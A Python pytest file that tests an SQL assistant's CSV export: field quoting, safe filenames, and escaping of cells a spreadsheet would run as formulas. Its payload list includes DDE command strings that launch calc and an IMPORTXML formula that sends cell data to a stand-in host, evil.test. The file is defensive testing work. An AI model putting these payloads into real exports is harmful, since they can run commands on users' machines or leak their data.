from __future__ import annotations

import pytest

from sql_assistant.platform.reporting.result_export import (
    csv_export_filename,
    formula_safe_cell,
    rows_to_csv,
)

# Values a spreadsheet would evaluate as a formula, so the export must escape
# them. The apostrophe is consumed by Excel/Sheets and the rest renders as text.
FORMULA_PAYLOADS = [
    "=1+1",
    "=cmd|' /C calc'!A0",
    '=IMPORTXML(CONCAT("http://evil.test/?v=", A1), "//a")',
    "@SUM(1+1)",
    "+cmd|' /C calc'!A0",
    "-2+3+cmd|' /C calc'!A0",
    "--comment",
    "=HYPERLINK(\"http://evil.test\",\"click\")",
    "\t=1+1",
    "\r=1+1",
    "   =1+1",
    "\tplain text after a tab",
    "@",
    "-",
]

# Values that must survive untouched: real numbers (including negative and
# signed ones) and ordinary text.
UNTOUCHED_VALUES = [
    "-42",
    "-3.14",
    "-1e5",
    "-1E-5",
    "-.5",
    "+42",
    "+1.5e3",
    "0",
    "42",
    "3.14",
    "Ada Lovelace",
    "a-b",
    "2026-08-03",
    "",
    "hello =world",
]


def test_rows_to_csv_quotes_special_characters() -> None:
    csv_text = rows_to_csv(
        ["name", "note"],
        [{"name": "Ada, Lovelace", "note": 'say "hi"\nthere'}],
    )

    lines = csv_text.splitlines()
    assert lines[0] == "name,note"
    assert lines[1] == '"Ada, Lovelace","say ""hi""'
    # The embedded newline keeps the quoted field spanning two lines.
    assert lines[2] == 'there"'


def test_rows_to_csv_renders_null_and_missing_as_empty() -> None:
    csv_text = rows_to_csv(
        ["a", "b", "c"],
        [{"a": None, "b": 0}],
    )

    assert csv_text.splitlines()[1] == ",0,"


def test_csv_export_filename_is_filesystem_safe() -> None:
    assert csv_export_filename("Top customers / 2026") == "Top-customers-2026.csv"
    assert csv_export_filename("***") == "report.csv"
    assert csv_export_filename("") == "report.csv"


@pytest.mark.parametrize("value", FORMULA_PAYLOADS)
def test_formula_payloads_are_escaped(value: str) -> None:
    assert formula_safe_cell(value) == f"'{value}"


@pytest.mark.parametrize("value", UNTOUCHED_VALUES)
def test_numbers_and_plain_text_are_untouched(value: str) -> None:
    assert formula_safe_cell(value) == value


def test_rows_to_csv_escapes_formula_cells() -> None:
    csv_text = rows_to_csv(
        ["name", "amount"],
        [
            {"name": "=cmd|' /C calc'!A0", "amount": -42},
            {"name": "Ada", "amount": -3.5},
        ],
    )

    lines = csv_text.splitlines()
    assert lines[0] == "name,amount"
    # The formula is neutralized; the negative numbers stay numeric. No quoting
    # is added because the guarded value holds no comma, quote, or newline.
    assert lines[1] == "'=cmd|' /C calc'!A0,-42"
    assert lines[2] == "Ada,-3.5"


def test_rows_to_csv_still_quotes_a_guarded_cell_that_needs_it() -> None:
    csv_text = rows_to_csv(["formula"], [{"formula": '=CONCAT("a,b")'}])

    assert csv_text.splitlines()[1] == '"\'=CONCAT(""a,b"")"'


def test_rows_to_csv_escapes_a_formula_column_name() -> None:
    """A column name comes from the user's database, so it is guarded too."""

    csv_text = rows_to_csv(["=1+1"], [{"=1+1": "x"}])

    assert csv_text.splitlines()[0] == "'=1+1"
